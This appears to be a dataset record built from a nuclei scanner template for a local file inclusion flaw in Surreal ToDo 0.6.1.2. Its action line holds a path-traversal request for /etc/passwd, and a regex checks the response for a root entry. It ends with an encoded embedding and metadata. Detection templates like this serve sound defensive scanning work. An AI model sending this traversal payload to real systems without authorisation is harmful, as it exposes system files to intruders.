# Slot: cacfaaa5af937c3b
## Domain
security/nuclei/high

## Invariant
Surreal ToDo 0.6.1.2 - Local File Inclusion

## Context
tags: surreal, lfi, edb, vuln
cwe: CWE-22
provenance: nuclei-templates/http/vulnerabilities/other/surrealtodo-lfi.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?content=../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:[x*]:0:0'] cond=or
- status part=body values=[200] cond=or

## Embedding
7O//BRvv9/j09w78/AALAPEC9QcXCBj79wz8+AfLBvj3+A4E9AD+AwH+9Pn3AAAP/wwOAv4X+QcYAQYUCQreCAL98vr/Cvn+BB8Z/w317wD7/fTvBAoECvwG/vcYCQD/Dv//f+sABAEKDP73BwYL+QfkDOkEAQQFCgUR/fv//QwNCvMKBfz3BP35EvUKAvL8/wHhAv7/8wbpCgT+FADzCgDw/CDu8PIM//n8BAv4Afz/DPkU+PD7Fvnj9f/5CvoH8f0L8w3zAeweEgL68wX39QD17/0GD+z7+AIZ/vXx5p799fL28fr6/QoO/vHr+AMT9/cJ9//m/wEBJQ0N6PwPBeMD9/wMEQz7A/b0DPoFBBX9AAz0ChD+8gsIBQ4EAfQa/wX7IPkOGgP1BQsD/vz6Bf8J/fITBPIYCgP+AQEU+KcGHQr5DAv28gQB/vb49wb8AhPw+Pw/A+8I/wMGAAIW+QAFBAACAPfwCO3+9u0FCwb1DAnvAA8IDe77BhP+B/7m

## Metadata
- source: marked
- severity: high
